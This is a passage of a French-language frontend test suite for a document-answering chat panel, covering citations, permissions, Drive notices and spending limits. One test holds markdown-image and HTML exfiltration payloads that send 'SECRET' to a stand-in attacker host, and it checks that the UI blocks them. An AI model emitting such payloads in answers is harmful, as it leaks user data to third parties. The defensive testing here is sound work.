    await screen.findByText('Qwen3 1.7B (local)')
    await send(RAW_TYPED)

    const marker = await screen.findByRole('button', { name: 'Ouvrir la source 1' })
    expectFormed(document.body)
    expect(screen.getByRole('heading', { name: RAW })).toBeInTheDocument()
    await userEvent.click(marker)
    const passage = await screen.findByRole('region', { name: 'Source 1' })
    // The name of the document, then the passage.
    expect(await within(passage).findAllByText(RAW)).toHaveLength(2)
  })

  it('brouillon sans action, remplacé en entier (spec 025, AC-14)', async () => {
    const stream = controlledStream()
    ragBackend({ [RAG_STREAM]: stream.handler })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')

    stream.push(
      ragMetadata +
        STEPS +
        ev('token', { text: '## Brouillon\n\n**Trois** [guide](https://guide.example/) [1].' }) +
        ev('token', { text: '\n\n| a | b |\n|---|---|\n| 1 | 2 |' }),
    )
    const draft = await screen.findByRole('heading', { name: 'Brouillon' })
    await screen.findByRole('table')
    // Told apart by its colour, until it is verified.
    expect(draft.closest('.text-muted')).not.toBeNull()
    expect(screen.getByText('Trois').tagName).toBe('STRONG')
    for (const name of [/guide/, /source/, /Copier/, /Exporter/]) {
      expect(screen.queryByRole('button', { name })).not.toBeInTheDocument()
    }

    stream.push(VERIFICATION + final() + DONE)
    stream.end()
    expect(await screen.findByRole('button', { name: 'Ouvrir la source 1' })).toBeInTheDocument()
    expect(draft).not.toBeInTheDocument()
    expect(screen.queryByRole('table')).not.toBeInTheDocument()
  })

  it('la réponse vérifiée remplace un brouillon différent', async () => {
    // The verified answer keeps one marker per kept citation ([1]), never the draft's raw markers.
    ragBackend({ [RAG_STREAM]: ANSWERED })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')

    expect(await screen.findByText(/Le préavis est de 3 mois/)).toHaveTextContent(
      'Le préavis est de 3 mois [1].',
    )
    expect(screen.queryByText(/trois mois/)).not.toBeInTheDocument()
    expect(screen.queryByText(/a1b2c3d4/)).not.toBeInTheDocument()
  })

  it('réponse piégée : aucune image ni balise, un lien qui demande, aucune requête', async () => {
    // AC-74 in the chat: the draft and the verified answer hold a remote image and a link.
    const image = '![x](https://attaquant.example/?d=SECRET)'
    const link = '[site](https://attaquant.example)'
    const html = '<img src="https://attaquant.example/p.png"><a href="https://attaquant.example">a</a>'
    const stream = controlledStream()
    const spy = ragBackend({ [RAG_STREAM]: stream.handler })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    const { length: before } = spy.mock.calls

    await send('Quel préavis ?')
    stream.push(ragMetadata + STEPS + ev('token', { text: `Brouillon ${image} ${html}` }))
    expect(await screen.findByText(`Brouillon ${image} ${html}`)).toBeInTheDocument()
    expect(document.querySelector('img, a, script')).toBeNull()

    stream.push(VERIFICATION + final({ text: `Vérifiée ${image} ${link} ${html} [1].` }) + DONE)
    stream.end()

    const answer = await screen.findByText(/^Vérifiée/)
    expect(answer).toHaveTextContent(`Vérifiée ${image} site ${html} [1].`)
    expect(document.querySelector('img, a, script, iframe')).toBeNull()
    expect(screen.queryByRole('link')).not.toBeInTheDocument()
    // The link is a button, which asks first (spec 025, FR-8).
    await userEvent.click(within(answer).getByRole('button', { name: 'site' }))
    expect(screen.getByRole('alertdialog')).toHaveTextContent('https://attaquant.example')
    // Only the stream itself: no request to the remote host.
    expect(spy.mock.calls.length - before).toBe(1)
  })

  it("étapes affichées dans l'ordre", async () => {
    ragBackend({ [RAG_STREAM]: ANSWERED })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')

    await screen.findByText(/Le préavis est de 3 mois/)
    await userEvent.click(screen.getByRole('button', { name: '3 étapes' }))
    const steps = screen.getByRole('list', { name: 'Étapes' })
    expect(within(steps).getAllByRole('listitem').map((li) => li.textContent)).toEqual([
      'Recherche dans les documents · 6 passages trouvés dans 2 documents Terminée',
      'Génération de la réponse Terminée',
      'Vérification des sources Terminée',
    ])
  })

  it('aucun modèle permis : contacter un administrateur', async () => {
    // AC-68: none of Acme's allowed models is permitted for confidential bases.
    const spy = ragBackend({
      [RAG_MODELS]: json({
        models: [],
        default_model_id: null,
        confidential_scope: true,
        not_permitted_for_confidential: [OPUS_MODEL],
      }),
    })
    await openRag()
    await chooseBase('RH')

    expect(
      await screen.findByText(
        "Aucun modèle n'est permis pour les bases confidentielles dans votre organisation. Contactez un administrateur.",
      ),
    ).toBeInTheDocument()
    await userEvent.type(screen.getByLabelText('Message'), 'Quel préavis ?{Enter}')
    expect(sendButton()).toBeDisabled()
    expect(callsTo(spy, RAG_STREAM)).toHaveLength(0)
  })

  it.each([
    [
      'no_source',
      STEPS + ev('token', { text: 'Sans source.' }) + VERIFICATION,
    ],
    [
      'no_documents',
      ev('step', { name: 'retrieval', status: 'start' }) +
        ev('step', { name: 'retrieval', status: 'end', passages: 0, documents: 0 }) +
        VERIFICATION,
    ],
  ] as const)('issues no_source et no_documents [%s]', async (outcome, events) => {
    ragBackend({
      [RAG_STREAM]: sse(
        ragMetadata + events + final({ text: '', outcome, citations: [] }) + DONE,
      ),
    })
    await openRag()
    await chooseBase('Contrats')
    await screen.findByRole('combobox', { name: 'Modèle' })

    await send('Une question')

    expect(await screen.findByText(OUTCOME_MESSAGES[outcome])).toBeInTheDocument()
    expect(screen.queryByText('Sans source.')).not.toBeInTheDocument()
    expect(screen.queryByRole('button', { name: /^Sources/ })).not.toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
  })

  it("aucun passage : l'étape le dit", async () => {
    ragBackend({
      [RAG_STREAM]: sse(
        ragMetadata +
          ev('step', { name: 'retrieval', status: 'start' }) +
          ev('step', { name: 'retrieval', status: 'end', passages: 0, documents: 0 }) +
          final({ text: '', outcome: 'no_documents', citations: [] }) +
          DONE,
      ),
    })
    await openRag()
    await chooseBase('Contrats')
    await screen.findByRole('combobox', { name: 'Modèle' })

    await send('Une question')

    await screen.findByText(OUTCOME_MESSAGES.no_documents)
    await userEvent.click(screen.getByRole('button', { name: '1 étape' }))
    expect(
      within(screen.getByRole('list', { name: 'Étapes' }))
        .getAllByRole('listitem')
        .map((li) => li.textContent),
    ).toEqual(['Recherche dans les documents · aucun passage trouvé Terminée'])
  })

  it("avertissement d'accès partiel", async () => {
    // FR-47: Alice can still read 1 of the 2 bases of the conversation.
    ragBackend({
      [RAG_STREAM]: sse(
        ragMetadata +
          ev('notice', { code: 'partial_access', readable: 1, total: 2 }) +
          STEPS +
          DRAFT +
          VERIFICATION +
          final() +
          DONE,
      ),
    })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')

    expect(
      await screen.findByText(partialAccessMessage({ readable: 1, total: 2 })),
    ).toBeInTheDocument()
    expect(
      screen.getByText(
        "Vous n'avez plus accès à 1 des 2 bases de cette conversation. La réponse ne porte que sur celles que vous pouvez encore lire.",
      ),
    ).toBeInTheDocument()
    expect(await screen.findByText(/Le préavis est de 3 mois/)).toBeInTheDocument()
  })

  it.each([
    ['knowledge_base_not_found', 404],
    ['not_a_knowledge_base_member', 403],
    ['knowledge_bases_required', 422],
    ['conversation_knowledge_bases_fixed', 409],
    ['no_readable_knowledge_base', 409],
    ['model_not_confidential', 403],
    ['no_confidential_model', 409],
    ['conversation_model_not_confidential', 409],
    ['embedding_model_unavailable', 503],
  ] as const)('refus avant le flux : message propre au code [%s]', async (code, status) => {
    const spy = ragBackend({ [RAG_STREAM]: apiError(status, code, 'Raw server message.') })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')

    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor(code))
    expect(screen.queryByText(/Raw server message/)).not.toBeInTheDocument()
    // Refused before the stream: no conversation started, the bases may still be changed.
    expect(basesGroup()).toBeInTheDocument()
    expect(screen.queryByRole('list', { name: 'Étapes' })).not.toBeInTheDocument()
    expect(callsTo(spy, RAG_STREAM)).toHaveLength(1)
  })

  it.each([
    ['final mal formé', ev('final', { text: 'Vérifié ?', outcome: 'bogus', citations: [], message_id: MSG_ID })],
    ['final aux citations mal formées', final({ citations: [{ ...CITATION_1, n: 0 }] })],
    ['final absent', ''],
  ])('done sans final valide : une erreur, jamais le brouillon [%s]', async (_case, last) => {
    // Decided after T056: the streamed text is an unverified draft; it never stays on screen.
    ragBackend({ [RAG_STREAM]: sse(ragMetadata + STEPS + DRAFT + VERIFICATION + last + DONE) })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')

    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('agent_error'))
    expect(screen.queryByText(/trois mois/)).not.toBeInTheDocument()
    expect(screen.queryByText(/a1b2c3d4/)).not.toBeInTheDocument()
    expect(screen.queryByText(/Vérifié/)).not.toBeInTheDocument()
    expect(screen.queryByRole('button', { name: /^Sources/ })).not.toBeInTheDocument()
  })

  it('erreur pendant le flux : son message, jamais le brouillon', async () => {
    ragBackend({
      [RAG_STREAM]: sse(
        ragMetadata +
          STEPS +
          DRAFT +
          ev('error', { code: 'model_unavailable', message: 'Ollama secret details' }) +
          DONE,
      ),
    })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')

    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Le modèle Qwen3 1.7B (local) est momentanément indisponible.',
    )
    expect(screen.queryByText(/trois mois/)).not.toBeInTheDocument()
    expect(screen.queryByText(/secret/)).not.toBeInTheDocument()
  })

  it('Nouveau : les bases sont à choisir de nouveau', async () => {
    const spy = ragBackend({ [RAG_STREAM]: ANSWERED })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')
    await screen.findByText('Bases : RH')

    await userEvent.click(screen.getByRole('button', { name: 'Nouveau' }))

    await screen.findByRole('group', { name: 'Bases de la conversation' })
    expect(within(basesGroup()).getByRole('checkbox', { name: 'RH (Confidentiel)' })).not.toBeChecked()
    expect(screen.getByText("Choisissez d'abord les bases de la conversation.")).toBeInTheDocument()
    expect(screen.queryByText('Bases : RH')).not.toBeInTheDocument()
    expect(screen.queryByText(/Le préavis est de 3 mois/)).not.toBeInTheDocument()
    await vi.waitFor(() => expect(callsTo(spy, KB_LIST)).toHaveLength(2))
  })

  const agentOptions = () =>
    within(screen.getByRole('combobox', { name: 'Assistant' }))
      .getAllByRole('option')
      .map((o) => o.textContent)

  it('sans knowledge_bases:use, rag absent du sélecteur', async () => {
    // T086: agents:use without knowledge_bases:use (permissions, never a role).
    const spy = ragBackend({})
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })

    expect(agentOptions()).toEqual(['Forge', 'Assistant'])
    expect(screen.queryByRole('option', { name: 'Documents' })).not.toBeInTheDocument()
    expect(screen.queryByRole('group', { name: 'Bases de la conversation' })).not.toBeInTheDocument()
    expect(callsTo(spy, KB_LIST)).toHaveLength(0)
    expect(callsTo(spy, RAG_MODELS)).toHaveLength(0)
  })

  it('« Répondre avec un tableau » : le bouton selon l’assistant (spec 027, AC-8)', async () => {
    // Dave and the shared agents: in ConfiguredConversation.test.tsx.
    const names = ['assistant', 'rag', 'analyst']
    const spy = ragBackend({
      'GET /api/agents': json(names.map((name) => ({ name, description: '' }))),
      [RAG_STREAM]: ANSWERED,
    })
    render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    const picker = await screen.findByRole('combobox', { name: 'Assistant' })
    const offered: Record<string, boolean> = {}
    for (const name of names) {
      await userEvent.selectOptions(picker, name)
      expect(screen.getByLabelText('Message')).toBeInTheDocument()
      await openAdd()
      offered[name] = screen.queryByRole('button', { name: /tableau/ }) !== null
    }
    expect(offered).toEqual({ assistant: false, rag: true, analyst: false })

    // The first question goes with its bases and its model, as without it.
    await userEvent.selectOptions(picker, 'rag')
    await chooseBase('RH')
    await userEvent.click(screen.getByRole('button', { name: 'Répondre avec un tableau' }))
    await send('Quels loyers ?')
    await vi.waitFor(() => expect(callsTo(spy, RAG_STREAM)).toHaveLength(1))
    expect(callsTo(spy, RAG_STREAM)[0].body).toEqual({
      message: 'Quels loyers ?',
      model_id: QWEN_MODEL.id,
      knowledge_base_ids: [KB_RH.id],
      as_table: true,
    })
  })

  it('avec knowledge_bases:use, rag présent ; assistant toujours présent', async () => {
    ragBackend({})
    render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    await screen.findByRole('combobox', { name: 'Assistant' })

    expect(agentOptions()).toEqual(['Forge', 'Assistant', 'Documents'])
    expect(screen.getByRole('combobox', { name: 'Assistant' })).toHaveValue('assistant')
  })

  it.each([
    ['analyst', 'Analyste'],
    ['mission', 'Mission'],
  ])('%s : proposé avec les deux permissions, jamais à un Invité', async (name, label) => {
    // Specs 012 (FR-1) and 033 (FR-4): `agents:use` and `knowledge_bases:use`, whatever is listed.
    const list = json([{ name, description: 'Reads whole documents' }])
    const routes = {
      'GET /api/agents': list,
      'GET /api/configured-agents': json([]),
      'GET /api/missions/preparation-costs': json([]),
    }
    const spy = ragBackend(routes)
    const { unmount } = render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    expect(agentOptions()).toEqual([label])
    unmount()

    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    expect(await screen.findByText('Aucun assistant disponible.')).toBeInTheDocument()
    expect(screen.queryByText(label)).not.toBeInTheDocument()
    cleanup()

    const before = callsTo(spy, 'GET /api/agents').length
    render(<ChatPanel orgId={ORG} permissions={GUEST_PERMISSIONS} />)
    expect(await screen.findByText(NO_AGENT)).toBeInTheDocument()
    expect(callsTo(spy, 'GET /api/agents')).toHaveLength(before)
  })

  it("permission retirée : la conversation rag n'est plus ouverte, assistant reste", async () => {
    // The permissions of the active organization are read again (e.g. after a change of role).
    const spy = ragBackend({ [RAG_STREAM]: ANSWERED })
    const { rerender } = render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    await userEvent.selectOptions(await screen.findByRole('combobox', { name: 'Assistant' }), 'rag')
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')
    await screen.findByText(/Le préavis est de 3 mois/)

    rerender(<ChatPanel orgId={ORG} permissions={MEMBER} />)

    expect(agentOptions()).toEqual(['Forge', 'Assistant'])
    expect(screen.getByRole('combobox', { name: 'Assistant' })).toHaveValue('assistant')
    expect(screen.queryByText(/Le préavis est de 3 mois/)).not.toBeInTheDocument()
    expect(screen.queryByText('Bases : RH')).not.toBeInTheDocument()
    expect(screen.getByRole('heading', { name: 'Que voulez-vous savoir ?' })).toBeInTheDocument()
    expect(callsTo(spy, RAG_STREAM)).toHaveLength(1)
  })

  /** A verified answer with its marker [1], citation 1 answered by the server at each opening. */
  async function answered() {
    ragBackend({
      [RAG_STREAM]: ANSWERED,
      [citationRoute(1)]: json({ status: 'available', citation: CITATION_1 }),
    })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')
    return screen.findByRole('button', { name: 'Ouvrir la source 1' })
  }

  it('activer [n] place le focus sur la source ouverte', async () => {
    // T085: the citation opens under the answer, the focus goes to its title.
    const marker = await answered()

    await userEvent.click(marker)

    const region = await screen.findByRole('region', { name: 'Source 1' })
    const title = within(region).getByText('Source 1')
    expect(title).toHaveFocus()
    expect(title).toHaveAttribute('tabindex', '-1')
    // Still there once the passage is read.
    expect(await within(region).findByText(CITATION_1.text)).toBeInTheDocument()
    expect(title).toHaveFocus()

    // With the keyboard too, and again on the same citation.
    marker.focus()
    await userEvent.keyboard('{Enter}')
    expect(within(await screen.findByRole('region', { name: 'Source 1' })).getByText('Source 1')).toHaveFocus()
  })

  it('fermer la source rend le focus au marqueur', async () => {
    const marker = await answered()
    const region = () => screen.findByRole('region', { name: 'Source 1' })

    // Escape, from inside the citation.
    marker.focus()
    await userEvent.keyboard('{Enter}')
    await within(await region()).findByText(CITATION_1.text)
    await userEvent.keyboard('{Escape}')
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(marker).toHaveFocus()

    // Its « Fermer » button.
    await userEvent.keyboard('{Enter}')
    await userEvent.click(within(await region()).getByRole('button', { name: 'Fermer la source 1' }))
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(marker).toHaveFocus()

    // From the list too.
    await userEvent.click(marker)
    await region()
    await userEvent.click(screen.getByRole('button', { name: 'Toutes les sources' }))
    await userEvent.keyboard('{Escape}')
    expect(screen.queryByRole('region', { name: /^Source/ })).not.toBeInTheDocument()
    expect(marker).toHaveFocus()
  })

  it('la place du passage n’existe que pendant qu’une source est ouverte (spec 025, FR-33)', async () => {
    const marker = await answered()
    // `ChatFrame` makes room for `data-source`: without any, the answer has the whole width.
    const place = () => document.querySelector('[data-source]')
    expect(place()).toBeNull()
    expect(screen.queryByText(/passage cité/)).not.toBeInTheDocument()

    await userEvent.click(marker)
    expect(place()).toContainElement(await screen.findByRole('region', { name: 'Source 1' }))
    expect(place()?.closest('.isolate')).toHaveClass('split:has-data-source:[--source:51%]')

    await userEvent.click(screen.getByRole('button', { name: 'Fermer la source 1' }))
    expect(place()).toBeNull()
  })
})

describe('ChatPanel — une seule source ouverte (spec 009)', () => {
  it("ouvrir une source ferme celle d'une autre réponse, le focus revient au bon marqueur", async () => {
    // On a large screen, both would lie at the same place, the hidden one still in the tab order.
    const second = '1c9d2f5e-3c1a-4d7e-9f00-1a2b3c4d5e70'
    const of = (id: string) => sse(ragMetadata + STEPS + final({ message_id: id }) + DONE)
    ragBackend({
      [RAG_STREAM]: [of(MSG_ID), of(second)],
      [citationRoute(1)]: json({ status: 'available', citation: CITATION_1 }),
      [citationRoute(1).replace(MSG_ID, second)]: json({
        status: 'available',
        citation: { ...CITATION_1, text: 'Passage de la seconde réponse.' },
      }),
    })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')
    await screen.findByRole('button', { name: 'Ouvrir la source 1' })
    await send('Et pour un cadre ?')
    await vi.waitFor(() =>
      expect(screen.getAllByRole('button', { name: 'Ouvrir la source 1' })).toHaveLength(2),
    )
    const [first, last] = screen.getAllByRole('button', { name: 'Ouvrir la source 1' })
    const opened = () => screen.getAllByRole('region', { name: 'Source 1' })

    await userEvent.click(first)
    await screen.findByText(CITATION_1.text)
    await userEvent.click(last)

    expect(await screen.findByText('Passage de la seconde réponse.')).toBeInTheDocument()
    expect(opened()).toHaveLength(1)
    expect(screen.queryByText(CITATION_1.text)).not.toBeInTheDocument()
    expect(within(opened()[0]).getByText('Source 1')).toHaveFocus()
    expect(document.querySelectorAll('[data-source]')).toHaveLength(1)

    await userEvent.keyboard('{Escape}')
    expect(screen.queryByRole('region', { name: 'Source 1' })).not.toBeInTheDocument()
    expect(last).toHaveFocus()

    // From the first answer again: asked again, alone, and closed back to its own marker.
    await userEvent.click(first)
    expect(await screen.findByText(CITATION_1.text)).toBeInTheDocument()
    expect(opened()).toHaveLength(1)
    await userEvent.keyboard('{Escape}')
    expect(first).toHaveFocus()
  })
})

describe('ChatPanel — documents Drive (spec 006)', () => {
  const notice = (reason: string) => ev('notice', { code: 'drive_excluded', reason })
  const stream = (before: string, extra = {}) =>
    sse(ragMetadata + before + STEPS + DRAFT + VERIFICATION + final(extra) + DONE)

  async function ask(handler: Handler, openMyDrive: (() => void) | null = null) {
    ragBackend({ [RAG_STREAM]: handler })
    await openRag(openMyDrive)
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')
  }

  it.each([
    [
      'drive_not_connected',
      'Les documents venus de Drive ne sont pas pris en compte : connectez votre Drive.',
    ],
    [
      'drive_reconnect_required',
      'Les documents venus de Drive ne sont pas pris en compte : renouvelez la connexion de votre Drive.',
    ],
  ])('avertissement Drive non connecté avec accès à Mon Drive [%s]', async (reason, message) => {
    const openMyDrive = vi.fn()
    await ask(stream(notice(reason)), openMyDrive)

    expect(await screen.findByText(message)).toHaveAttribute('role', 'status')
    // The answer from the uploaded documents is there as usual.
    expect(await screen.findByText(/Le préavis est de 3 mois/)).toBeInTheDocument()
    await userEvent.click(screen.getByRole('button', { name: 'Ouvrir Mon Drive' }))
    expect(openMyDrive).toHaveBeenCalledOnce()
  })

  it.each(['drive_unreachable', 'drive_unavailable'] as const)(
    'Drive injoignable : avertissement générique [%s]',
    async (reason) => {
      await ask(stream(notice(reason)), vi.fn())
      expect(await screen.findByText(DRIVE_NOTICE_MESSAGES[reason])).toBeInTheDocument()
      expect(await screen.findByText(/Le préavis est de 3 mois/)).toBeInTheDocument()
      expect(screen.queryByRole('button', { name: 'Ouvrir Mon Drive' })).not.toBeInTheDocument()
    },
  )

  it("l'avertissement reste quand aucune réponse n'est donnée, ou après une erreur", async () => {
    const none = { text: '', outcome: 'no_source', citations: [] }
    await ask(stream(notice('drive_not_connected'), none))
    expect(await screen.findByText(OUTCOME_MESSAGES.no_source)).toBeInTheDocument()
    expect(screen.getByText(DRIVE_NOTICE_MESSAGES.drive_not_connected)).toBeInTheDocument()

    vi.restoreAllMocks()
    const failed = ev('error', { message: 'Raw.', code: 'agent_error' })
    ragBackend({ [RAG_STREAM]: sse(ragMetadata + notice('drive_not_connected') + failed + DONE) })
    await send('Et ensuite ?')
    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('agent_error'))
    expect(screen.getAllByText(DRIVE_NOTICE_MESSAGES.drive_not_connected)).toHaveLength(2)
  })

  it("aucune mention d'exclusion", async () => {
    // AC-63: Eve, connected, some Drive documents left out for her. The server says nothing of it;
    // were it to leak a count or an unknown notice, the screen would stay the same.
    const leaky =
      ev('notice', { code: 'drive_excluded', reason: 'excluded_files', excluded: 3 }) +
      ev('notice', { code: 'documents_excluded', count: 3 }) +
      ev('step', { name: 'live_check', excluded: 3 })
    const screens: (string | null)[] = []
    for (const before of ['', leaky]) {
      await ask(stream(before, { excluded: 3 }))
      await screen.findByText(/Le préavis est de 3 mois/)
      await userEvent.click(screen.getByRole('button', { name: '3 étapes' }))
      expect(screen.getByText('Vérification des sources')).toBeVisible()
      screens.push(document.body.textContent)
      cleanup()
      vi.restoreAllMocks()
    }
    expect(screens[0]).toBe(screens[1])
    expect(screens[0]).not.toMatch(/drive|exclu|masqu|écart|laissé/i)
  })
})

describe('ChatPanel — Invité (spec 009)', () => {
  const agent = `/api/configured-agents/${AGENT_JURIDIQUE.id}`
  const MINE = 'GET /api/configured-agents'

  it('guest sees shared agents only', async () => {
    // AC-14, AC-15, AC-16: Dave, Reader of « Contrats », whose mounted folder is not for him.
    const spy = mockFetch({
      [MINE]: json([AGENT_JURIDIQUE]),
      [`GET ${agent}/models`]: json(USABLE_DEFAULT_ONLY),
      [`POST ${agent}/stream`]: sse(
        metadata() +
          ev('notice', { code: 'drive_excluded', reason: 'drive_not_permitted' }) +
          STEPS +
          final() +
          DONE,
      ),
      [citationRoute(1)]: json({ status: 'available', citation: CITATION_1 }),
    })
    render(
      <OpenMyDriveProvider value={vi.fn()}>
        <ChatPanel orgId={ORG} permissions={GUEST_PERMISSIONS} />
      </OpenMyDriveProvider>,
    )

    // The only agent shared with him is open; no agent of Forge is offered.
    expect(await screen.findByRole('combobox', { name: 'Assistant' })).toHaveValue(AGENT_JURIDIQUE.id)
    expect(
      screen.getAllByRole('option').map((o) => o.textContent),
    ).toEqual(['Juridique · Alice'])
    expect(screen.queryByRole('group', { name: 'Assistants intégrés' })).not.toBeInTheDocument()
    await send('Quel préavis ?')

    // The Drive notice, without a way to connect: it would change nothing.
    expect(await screen.findByText(DRIVE_NOTICE_MESSAGES.drive_not_permitted)).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'Ouvrir Mon Drive' })).not.toBeInTheDocument()
    // The passage cited, without its original.
    await userEvent.click(await screen.findByRole('button', { name: 'Ouvrir la source 1' }))
    expect(await screen.findByText(CITATION_1.text)).toBeInTheDocument()
    expect(
      screen.queryByRole('button', { name: "Télécharger l'original" }),
    ).not.toBeInTheDocument()

    const paths = calls(spy).map((c) => c.path)
    expect(paths.filter((p) => /^\/api\/(agents|knowledge-bases|drive)/.test(p))).toEqual([])
  })

  it("sans assistant partagé : le message, sans aucun appel de plus", async () => {
    const spy = mockFetch({ [MINE]: json([]) })
    render(<ChatPanel orgId={ORG} permissions={GUEST_PERMISSIONS} />)

    expect(await screen.findByText(NO_AGENT)).toBeInTheDocument()
    expect(screen.queryByLabelText('Message')).not.toBeInTheDocument()
    expect(calls(spy).map((c) => c.path)).toEqual(['/api/configured-agents'])
  })
})

describe('ChatPanel — limites de dépense (spec 013)', () => {
  const MY_LIMIT = messageFor('spending_limit_reached', { spending: MY_LIMIT_REACHED })
  const field = () => screen.getByLabelText('Message')
  const free = { ...MY_LIMIT_REACHED, free_model_available: true }

  it('premier message refusé : pourquoi, quoi faire, et la question revient dans le champ', async () => {
    const spy = chatBackend({
      [MODELS]: json(BOTH),
      [STREAM]: [refusedByLimit(free), answer('Bonjour', GEMINI_MODEL)],
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')

    const alert = await screen.findByRole('alert')
    expect(alert).toHaveTextContent(
      'Vous avez atteint votre limite du mois. Elle se renouvelle le 1er février. Contactez un administrateur, ou commencez une conversation avec un modèle gratuit.',
    )
    expect(field()).toHaveValue('Salut')
    // Nothing was created: no exchange, and another model may still be chosen.
    expect(screen.queryByRole('heading', { name: 'Salut' })).not.toBeInTheDocument()
    await userEvent.selectOptions(screen.getByRole('combobox', { name: 'Modèle' }), GEMINI_MODEL.id)
    await userEvent.click(sendButton())

    expect(await screen.findByText('Bonjour')).toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
    expect(field()).toHaveValue('')
    expect(callsTo(spy, STREAM)[1].body).toEqual({ message: 'Salut', model_id: GEMINI_MODEL.id })
  })

  it('message suivant refusé : la conversation reste, et ce qui est tapé entre-temps aussi', async () => {
    let refuse: () => void = () => {}
    const waiting = new Promise<void>((resolve) => void (refuse = resolve))
    chatBackend({
      [STREAM]: [
        answer('Bonjour'),
        async (call) => {
          await waiting
          return refusedByLimit()(call)
        },
      ],
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')
    await screen.findByText('Bonjour')
    await send('Et ensuite ?')
    await userEvent.type(field(), 'Merci')
    refuse()

    expect(await screen.findByRole('alert')).toHaveTextContent(MY_LIMIT)
    expect(field()).toHaveValue('Et ensuite ? Merci')
    expect(screen.getByText('Bonjour')).toBeInTheDocument()
    expect(screen.getByRole('heading', { name: 'Salut' })).toBeInTheDocument()
    expect(screen.queryByRole('heading', { name: 'Et ensuite ?' })).not.toBeInTheDocument()
  })

  it.each([
    ['limite atteinte en route', { code: 'spending_limit_reached', spending: MY_LIMIT_REACHED }, STOPPED_BY_LIMIT],
    ['longueur maximale', { code: 'answer_truncated' }, ANSWER_CUT],
  ])("réponse de l'assistant, %s : le texte déjà écrit reste, avec la mention", async (_, notice, mention) => {
    chatBackend({
      [STREAM]: sse(
        metadata() + ev('token', { text: 'Voici le début' }) + ev('notice', notice) + DONE,
      ),
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')

    const said = await screen.findByText(mention)
    expect(said.closest('[role="status"]')).not.toBeNull()
    expect(screen.getByText('Voici le début')).toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
    // Only the limit has something more to say: when it starts again, and whom to ask.
    expect(screen.queryAllByText(MY_LIMIT)).toHaveLength(notice.code === 'answer_truncated' ? 0 : 1)
    expect(field()).toHaveValue('')
  })

  it.each<[string, Permission[], string]>([
    [
      'avec spending:manage',
      [...MEMBER, 'spending:manage'],
      "Vous pouvez changer cette limite dans l'onglet « Dépenses ».",
    ],
    [
      'sans elle, même avec toutes les autres',
      OWNER_PERMISSIONS.filter((p) => p !== 'spending:manage'),
      'Contactez un administrateur.',
    ],
  ])('quoi faire, avant la réponse et en route : %s', async (_, permissions, advice) => {
    chatBackend({
      'GET /api/configured-agents': json([]),
      [STREAM]: [
        sse(
          metadata() +
            ev('token', { text: 'Voici le début' }) +
            ev('notice', { code: 'spending_limit_reached', spending: MY_LIMIT_REACHED }) +
            DONE,
        ),
        refusedByLimit(),
      ],
    })
    render(<ChatPanel orgId={ORG} permissions={permissions} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')
    const stopped = (await screen.findByText(STOPPED_BY_LIMIT)).closest('[role="status"]')
    expect(stopped).toHaveTextContent(`se renouvelle le 1er février. ${advice}`)

    await send('Et ensuite ?')
    expect(await screen.findByRole('alert')).toHaveTextContent(
      `se renouvelle le 1er février. ${advice}`,
    )
  })

  it.each([
    ['avec du texte', final({ truncated: true }), 1],
    ['sans rien de vérifiable', final({ truncated: true, text: '', citations: [] }), 0],
  ])('réponse des documents coupée, %s : la mention', async (_, end, texts) => {
    ragBackend({ [RAG_STREAM]: sse(ragMetadata + STEPS + DRAFT + VERIFICATION + end + DONE) })
    await openRag()
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')

    expect(await screen.findByText(ANSWER_CUT)).toHaveAttribute('role', 'status')
    expect(screen.queryAllByText(/Le préavis est de 3 mois/)).toHaveLength(texts)
    // « not found » would be false: the answer was cut.
